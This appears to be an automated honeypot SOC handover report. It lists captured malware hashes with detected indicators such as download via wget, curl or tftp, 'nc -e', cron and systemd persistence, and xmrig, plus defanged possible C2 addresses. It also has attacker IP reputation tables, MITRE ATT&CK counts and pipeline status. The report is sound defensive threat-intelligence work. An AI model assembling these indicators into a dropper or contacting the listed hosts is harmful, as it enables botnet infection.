_`b1633346a694467b99d9596fe36d0cc88ff1f82f8e86f1c53d3218de1839a43e` (b1633346a694467b99d9596f...)_
- `Download via curl` — `curl`
- `chmod +x (make executable)` — `chmod +x`
- `Systemd persistence` — `systemctl enable`

_`b18ef28c6c0ab3b74f2eb936fe611ecab8ac0527d0ce9da11eb029c69eb4b32a` (b18ef28c6c0ab3b74f2eb936...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `RC script persistence` — `/etc/rc.`
- `IP:Port (possible C2)` — `143.203.219[.]50:87`

_`b25c3c740aead577c7c89894e80ee57c63d5acd78e62d789213fda023bfbaf3c` (b25c3c740aead577c7c89894...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `chmod +x (make executable)` — `chmod +x`

_`b694d9c69417fe8514f2ab80e7f73af18e0653ca774e4eb14c74a3775d69cc4a` (b694d9c69417fe8514f2ab80...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `chmod +x (make executable)` — `chmod +x`

_`b992e0488abed5c19f215626dee38cc4b7b92b918ab194e276924a462aa97c3f` (b992e0488abed5c19f215626...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Execution from /tmp` — `/tmp/bot`
- `chmod +x (make executable)` — `chmod +x`
- `Cron persistence` — `crontab`
- `RC script persistence` — `/etc/rc.`
- `Systemd persistence` — `systemctl enable`
- `IP:Port (possible C2)` — `64.89.161[.]96:55487`

_`bcc130d7635ef1ef7350d3135bf3e4abb606dce75f1972636144f96b12839425` (bcc130d7635ef1ef7350d313...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `chmod +x (make executable)` — `chmod +x`

_`bcfbd1d0c98844ddd4795a6df4e6431a494a0320c72413f188b50140cd30f506` (bcfbd1d0c98844ddd4795a6d...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Execution from /tmp` — `/tmp/bot`
- `chmod +x (make executable)` — `chmod +x`
- `Cron persistence` — `crontab`
- `RC script persistence` — `/etc/rc.`
- `Systemd persistence` — `systemctl enable`
- `IP:Port (possible C2)` — `64.89.160[.]222:55487`

_`bd065fb5504cd702dba8d6216d836617021e25be3002dc0bc8db43402ba7af55` (bd065fb5504cd702dba8d621...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Execution from /tmp` — `/tmp/bot`
- `chmod +x (make executable)` — `chmod +x`
- `Cron persistence` — `crontab`
- `RC script persistence` — `/etc/rc.`
- `Systemd persistence` — `systemctl enable`
- `IP:Port (possible C2)` — `64.89.161[.]96:55487`

_`c0523063abe84c4064e3fad4f5503f9a7ea500420ddf909ef4ae1979da45cc15` (c0523063abe84c4064e3fad4...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Execution from /tmp` — `/tmp/bins.sh`
- `chmod +x (make executable)` — `chmod +x`

_`c8545034cd4fe71eeadb24dacddc5da95c4311c7112c299f1325801f3e06f928` (c8545034cd4fe71eeadb24da...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Download via TFTP` — `tftp`
- `Download via ftpget` — `ftpget`
- `Execution from /tmp` — `/tmp/condi`
- `IP:Port (possible C2)` — `255.255.255[.]255:1900`

_`c86da460d1d2ff18647ad8d99d08b029e69764f253a635f565d42c3f00555ee4` (c86da460d1d2ff18647ad8d9...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Execution from /tmp` — `/tmp/bot`
- `chmod +x (make executable)` — `chmod +x`
- `Cron persistence` — `crontab`
- `RC script persistence` — `/etc/rc.`
- `Systemd persistence` — `systemctl enable`
- `IP:Port (possible C2)` — `64.89.161[.]96:55487`

_`cb1c3496202d7eb1803dc24fbecc332a245b52878084c1af23c2cca3ea52de09` (cb1c3496202d7eb1803dc24f...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Execution from /tmp` — `/tmp/bot`
- `chmod +x (make executable)` — `chmod +x`
- `Cron persistence` — `crontab`
- `RC script persistence` — `/etc/rc.`
- `Systemd persistence` — `systemctl enable`
- `IP:Port (possible C2)` — `64.89.161[.]96:55487`

_`cc87390d87be2b8377ffe32df42d30c56b46c0293ae7a126f466140ad2c2577f` (cc87390d87be2b8377ffe32d...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Execution from /tmp` — `/tmp/bot`
- `chmod +x (make executable)` — `chmod +x`
- `Cron persistence` — `crontab`
- `RC script persistence` — `/etc/rc.`
- `Systemd persistence` — `systemctl enable`
- `IP:Port (possible C2)` — `64.89.161[.]96:55487`

_`cd9655a77201f73e69953ec5b53f898de41983c1b4dcedd0c431955b9c20b241` (cd9655a77201f73e69953ec5...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Execution from /tmp` — `/tmp/bot`
- `chmod +x (make executable)` — `chmod +x`
- `Cron persistence` — `crontab`
- `RC script persistence` — `/etc/rc.`
- `Systemd persistence` — `systemctl enable`
- `IP:Port (possible C2)` — `64.89.160[.]222:55487`

_`d46555af1173d22f07c37ef9c1e0e74fd68db022f2b6fb3ab5388d2c5bc6a98e` (d46555af1173d22f07c37ef9...)_
- `Execution from /tmp` — `/tmp/clean_crontab`
- `Base64 decode (obfuscation)` — `base64 -d`
- `Cron persistence` — `crontab`

_`d58ed4e7cf9ab3181cb59e18050cd9d4c41b334f0f07be08abe5bafed5c04069` (d58ed4e7cf9ab3181cb59e18...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Execution from /tmp` — `/tmp/bot`
- `chmod +x (make executable)` — `chmod +x`
- `Cron persistence` — `crontab`
- `RC script persistence` — `/etc/rc.`
- `Systemd persistence` — `systemctl enable`
- `IP:Port (possible C2)` — `64.89.161[.]96:55487`

_`d59a4194ec66b508697d67d71b69f74f590e8a8bb346507075b3ded56854a374` (d59a4194ec66b508697d67d7...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Execution from /tmp` — `/tmp/bot`
- `chmod +x (make executable)` — `chmod +x`
- `Cron persistence` — `crontab`
- `RC script persistence` — `/etc/rc.`
- `Systemd persistence` — `systemctl enable`
- `IP:Port (possible C2)` — `64.89.161[.]96:55487`

_`d6f225d1c58a1ea7b4ee54afe26607b8f5d93c5ee3092e5ea4271ac7cc606890` (d6f225d1c58a1ea7b4ee54af...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Execution from /tmp` — `/tmp/bot`
- `chmod +x (make executable)` — `chmod +x`
- `Cron persistence` — `crontab`
- `RC script persistence` — `/etc/rc.`
- `Systemd persistence` — `systemctl enable`
- `IP:Port (possible C2)` — `64.89.160[.]222:55487`

_`daeb4dddaefa21f1e952b3a3e606f91d7c95955db3458730d30a0a218d005246` (daeb4dddaefa21f1e952b3a3...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Execution from /tmp` — `/tmp/bot`
- `chmod +x (make executable)` — `chmod +x`
- `Cron persistence` — `crontab`
- `RC script persistence` — `/etc/rc.`
- `Systemd persistence` — `systemctl enable`
- `IP:Port (possible C2)` — `64.89.161[.]96:55487`

_`dc1d50597225317d5a9f93841f59c6f03ace0fbe217a23246c2e8be4841e49b8` (dc1d50597225317d5a9f9384...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Download via TFTP` — `tftp`
- `chmod +x (make executable)` — `chmod +x`
- `IP:Port (possible C2)` — `168.220.248[.]106:9087`

_`dcac02c71bd67e7ce708e2fad709059b817ebdde9796542ef16855de5c7b9a41` (dcac02c71bd67e7ce708e2fa...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Execution from /tmp` — `/tmp/bot`
- `chmod +x (make executable)` — `chmod +x`
- `Cron persistence` — `crontab`
- `RC script persistence` — `/etc/rc.`
- `Systemd persistence` — `systemctl enable`
- `IP:Port (possible C2)` — `64.89.160[.]222:55487`

_`e096bf51ba4bb7e4791166f7a35befb5a74b9ed2794f80ef7b913c6f16f7bd41` (e096bf51ba4bb7e4791166f7...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `chmod +x (make executable)` — `chmod +x`

_`e0e21cf140a749c8b5a192067c7d57bec0ca935c5cfbd600bc4e8f6dbb2416a9` (e0e21cf140a749c8b5a19206...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Execution from /tmp` — `/tmp/bot`
- `chmod +x (make executable)` — `chmod +x`
- `Cron persistence` — `crontab`
- `RC script persistence` — `/etc/rc.`
- `Systemd persistence` — `systemctl enable`
- `IP:Port (possible C2)` — `64.89.161[.]96:55487`

_`e27e963b2b49cc758ddd65456d335d0183ca9ddc54349494d6a9f49d7c0603f4` (e27e963b2b49cc758ddd6545...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Download via TFTP` — `tftp`
- `chmod +x (make executable)` — `chmod +x`
- `Cron persistence` — `crontab`
- `IP:Port (possible C2)` — `255.255.255[.]255:1900`
- `Crypto miner binary` — `xmrig`

_`e479462010c2514b9fa8513bbd3d515fe665d58d6514f7e78411131ff3090ed9` (e479462010c2514b9fa8513b...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Execution from /tmp` — `/tmp/.sshd`
- `chmod +x (make executable)` — `chmod +x`
- `Cron persistence` — `crontab`
- `RC script persistence` — `/etc/rc.`
- `Hardware recon` — `cat /proc/cpuinfo`
- `IP:Port (possible C2)` — `91.199.133[.]133:8080`

_`e48278fbe3d856e7c8e337eb92c75044bd2c36edb467a40b19d4830d0fd47357` (e48278fbe3d856e7c8e337eb...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Download via TFTP` — `tftp`
- `Hardware recon` — `cat /proc/cpuinfo`

_`e59869b224e3485f299c1ce89d76b16c0d0f918e1b631777f91258a1c0a3a8af` (e59869b224e3485f299c1ce8...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `RC script persistence` — `/etc/rc.`
- `IP:Port (possible C2)` — `143.203.219[.]50:87`

_`e60956d9926d18dad03ca3fdf71dfe8e1ac47300c8fe12a4248354c60fbfba66` (e60956d9926d18dad03ca3fd...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Download via TFTP` — `tftp`
- `Netcat listener/exec` — `nc -e`
- `chmod +x (make executable)` — `chmod +x`
- `Cron persistence` — `crontab`

_`e7ffadca7485550fa00a049f12f3e7e957f7fc19dae3229927af7cc39b13ba46` (e7ffadca7485550fa00a049f...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Download via TFTP` — `tftp`
- `Download via ftpget` — `ftpget`
- `Execution from /tmp` — `/tmp/condi`
- `IP:Port (possible C2)` — `255.255.255[.]255:1900`

_`ec69d3e0d4d9e797c2942cd2aa177b269db94edf5bd104d7a8eb2ecc73029b4c` (ec69d3e0d4d9e797c2942cd2...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Download via TFTP` — `tftp`
- `chmod +x (make executable)` — `chmod +x`
- `Cron persistence` — `crontab`
- `IP:Port (possible C2)` — `255.255.255[.]255:1900`
- `Crypto miner binary` — `xmrig`

_`eff4cbad70d1a0cbf9c296ebb2ea16e25cf52cb961b278501081bd6a376f1652` (eff4cbad70d1a0cbf9c296eb...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Execution from /tmp` — `/tmp/bot`
- `chmod +x (make executable)` — `chmod +x`
- `Cron persistence` — `crontab`
- `RC script persistence` — `/etc/rc.`
- `Systemd persistence` — `systemctl enable`
- `IP:Port (possible C2)` — `64.89.161[.]96:55487`

_`f1bed76655cc8cce9ee9ac2857fed6b6cf1eb6a6d5446ae8144b6529d07ddf77` (f1bed76655cc8cce9ee9ac28...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `chmod +x (make executable)` — `chmod +x`

_`f29c23e3ce0a393d9cd5927b4873e8b9a4a8800e4a1270abfd8f279ae4041729` (f29c23e3ce0a393d9cd5927b...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `chmod +x (make executable)` — `chmod +x`

_`fab1754a61b7e16bb69883e2956615c2de9ec8b88fb265532ab71a5c8eedf4c4` (fab1754a61b7e16bb69883e2...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Execution from /tmp` — `/tmp/bot`
- `chmod +x (make executable)` — `chmod +x`
- `Cron persistence` — `crontab`
- `RC script persistence` — `/etc/rc.`
- `Systemd persistence` — `systemctl enable`
- `IP:Port (possible C2)` — `64.89.161[.]96:55487`

_`fd777ba283a28723e0634c7679224680b8499d438c885a755ebda8011fbf466a` (fd777ba283a28723e0634c76...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `chmod +x (make executable)` — `chmod +x`

_`ff0505f010971ddaa354ff717283644d446b6ae27bd9f8ce2ff4a7ea575d3d18` (ff0505f010971ddaa354ff71...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Download via TFTP` — `tftp`
- `Download via ftpget` — `ftpget`
- `Execution from /tmp` — `/tmp/condi`
- `IP:Port (possible C2)` — `255.255.255[.]255:1900`

---

## 🌐 Top Attacker IPs by Abuse Score

| IP | Country | ISP | Abuse Score | OTX Pulses |
|---|---|---|---|---|
| `119.96.173[.]169` | CN | CHINANET Hubei province network | **100** ⚠️ | 0 |
| `35.210.152[.]25` | BE | Google LLC | **100** ⚠️ | 15 |
| `112.219.151[.]50` | KR | LG Uplus | **100** ⚠️ | 50 |
| `150.158.131[.]124` | CN | Tencent Cloud Computing (Beijing) Co., Ltd | **100** ⚠️ | 3 |
| `186.139.222[.]37` | AR | Telecom Argentina S.A. | **100** ⚠️ | 6 |
| `47.236.165[.]237` | SG | Alibaba Cloud LLC | **100** ⚠️ | 50 |
| `80.11.205[.]254` | FR | Orange S.A. | **100** ⚠️ | 5 |
| `18.218.118[.]203` | US | Amazon Technologies Inc. | **100** ⚠️ | 50 |
| `152.52.15[.]213` | IN | BHARTI-AIRTEL | **100** ⚠️ | 50 |
| `36.37.73[.]242` | ID | BALAI BESAR PENGEMBANGAN INDUSTRI LOGAM DAN MESIN | **100** ⚠️ | 50 |

---

## 🎯 Top TTPs Observed (MITRE ATT&CK)

| TTP ID | Count |
|---|---|
| [T1592](https://attack.mitre.org/techniques/T1592) | 420 |
| [T1078](https://attack.mitre.org/techniques/T1078) | 384 |
| [T1059.004](https://attack.mitre.org/techniques/T1059/004) | 182 |
| [T1021.004](https://attack.mitre.org/techniques/T1021/004) | 65 |
| [T1105](https://attack.mitre.org/techniques/T1105) | 64 |

---

## 🔕 False Positive Summary (59 filtered)

| Reason | Count |
|---|---|
| AbuseIPDB score 0 below threshold 25 | 16 |
| AbuseIPDB score 17 below threshold 25 | 2 |
| AbuseIPDB score 19 below threshold 25 | 6 |
| AbuseIPDB score 20 below threshold 25 | 1 |
| AbuseIPDB score 21 below threshold 25 | 2 |
| AbuseIPDB score 23 below threshold 25 | 1 |
| AbuseIPDB score 24 below threshold 25 | 5 |
| Mass-scanner pattern: no commands, no downloads, ≤2 login attempts | 26 |

> FP threshold: AbuseIPDB score < 25. Known scanner ISPs auto-filtered.

---

## ⚙️ Pipeline Health

| Tool | Role | Status |
|---|---|---|
| Tool 05  | Network Monitor (port 2222) | ✅ HEALTHY |
| Tool 26  | Incident Timeline Generator | ✅ 583 cases |
| Tool 34  | Credential Extractor        | ✅ 2832 attempts |
| Tool 35  | SSH Fingerprint Aggregator  | ✅ 29 fingerprints |
| Tool 36  | Command Clustering          | ✅ 193 clusters |
| Tool 27  | Threat Intel Feeder         | ✅ 214 IPs enriched |
| Tool 29  | False Positive Tracker      | ✅ 59 filtered (10.1%) |
| Tool 30  | Metric Exporter             | ✅ stats.json written |
| Tool 30b | ASN Clustering              | ✅ 1 ASNs |
| Tool 31  | Malware Analyzer            | ✅ 838 files |
| Tool 33  | YARA Classifier             | ✅ 358 classified |
| Tool 28  | SOC Handover Report         | ✅ This report (v2.2) |

> **Report grouping:** 378 priority case(s) shown individually · 127 recon entry/entries in table (11 group(s) consolidating 30 session(s)).

---

## 📋 Standing Orders for Next Shift

- [ ] Verify honeypot is HEALTHY (Tool 05 green)
- [ ] Review any new HIGH/CRITICAL priority cases above
- [ ] Check AbuseIPDB for newly reported IPs from this shift
- [ ] If Cowrie captures a download, verify Tool 31 ran and check malware section
- [ ] Integrity baseline auto-recreates every 2 hours via pipeline

---

## 🛡️ CIS Controls Snapshot

| Control | Name | Status | Evidence |
|---|---|---|---|
| CIS-1 | Asset Inventory | ACTIVE | assets.json updated every pipeline run by Tool 05 — covers VM2 directly and VM1 via SSH relay |
| CIS-2 | Software Inventory | MONITORING | data/tool_manifest.json (pipeline.yml tools) + data/tool_manifest_enriched.json (enriched_corpus.yml tools) — both auto-generated each run, together tracking all active tools across both workflows, languages, and I/O paths |
| CIS-3 | Data Protection | ACTIVE | R2 archive encrypted at rest — thirha-raw-archive |
| CIS-4 | Secure Configuration | ACTIVE | haproxy.cfg, cowrie.cfg, VCN rules in config/ |
| CIS-5 | Account Management | ACTIVE | Two key pairs, dedicated cowrie user, no shared credentials |
| CIS-6 | Access Control | ACTIVE | Pipeline key vs personal key separation, GitHub Secrets |
| CIS-7 | Vulnerability Management | MONITORING | Oracle security patches — pending regular cadence |
| CIS-8 | Audit Log Management | ACTIVE | cowrie.json + cowrie.log dual streams, 59-day corpus |
| CIS-9 | Email/Web Protection | PLANNED | cloudflared tunnels planned — direct IP exposure currently |
| CIS-10 | Malware Defence | ACTIVE | Tool 31 malware analysis + Tool 33 YARA classification |
| CIS-11 | Data Recovery | ACTIVE | R2 archive, EBS snapshots, runbook recovery procedures |
| CIS-12 | Network Infrastructure | ACTIVE | VCN private networking, HAProxy TCP LB, Cloudflare DNS |

---

_Generated by THIR · Tool 28 v2.3 · SOC Handover Report Generator_  
_Pipeline: `Aegispub/thir-ha · Oracle Cloud HA_  
_Report time: 2026-11-29T19:47:38Z_
